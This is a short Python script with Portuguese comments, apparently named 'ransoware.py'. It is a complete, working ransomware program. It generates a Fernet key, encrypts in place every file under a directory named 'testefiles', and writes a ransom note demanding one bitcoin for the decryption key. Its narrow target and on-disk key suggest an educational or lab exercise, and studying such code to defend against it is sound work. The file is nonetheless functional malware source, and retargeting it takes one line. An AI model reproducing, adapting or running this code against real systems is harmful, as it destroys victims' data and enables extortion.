from cryptography.fernet import Fernet
import os

DIRETORIO_ALVO = "testefiles"
ARQUIVO_CHAVE = "chave.key"
ARQUIVO_RESGATE = "LEIA ISSO.txt"


# 1. Gerar uma chave de criptografia e salvar (apenas se ainda não existir)
def gerar_chave(caminho_chave=ARQUIVO_CHAVE):
    if os.path.exists(caminho_chave):
        return
    chave = Fernet.generate_key()
    with open(caminho_chave, "wb") as chave_file:
        chave_file.write(chave)


# 2. Carregar a chave salva
def carregar_chave(caminho_chave=ARQUIVO_CHAVE):
    with open(caminho_chave, "rb") as chave_file:
        return chave_file.read()


# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)


# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    if not os.path.isdir(diretorio):
        return lista
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in ("ransoware.py", ARQUIVO_CHAVE, ARQUIVO_RESGATE) and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open(ARQUIVO_RESGATE, "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados\n")


# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(DIRETORIO_ALVO)
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print(f"Processo concluído! {len(arquivos)} arquivo(s) processado(s) em '{DIRETORIO_ALVO}'.")


if __name__ == "__main__":
    main()
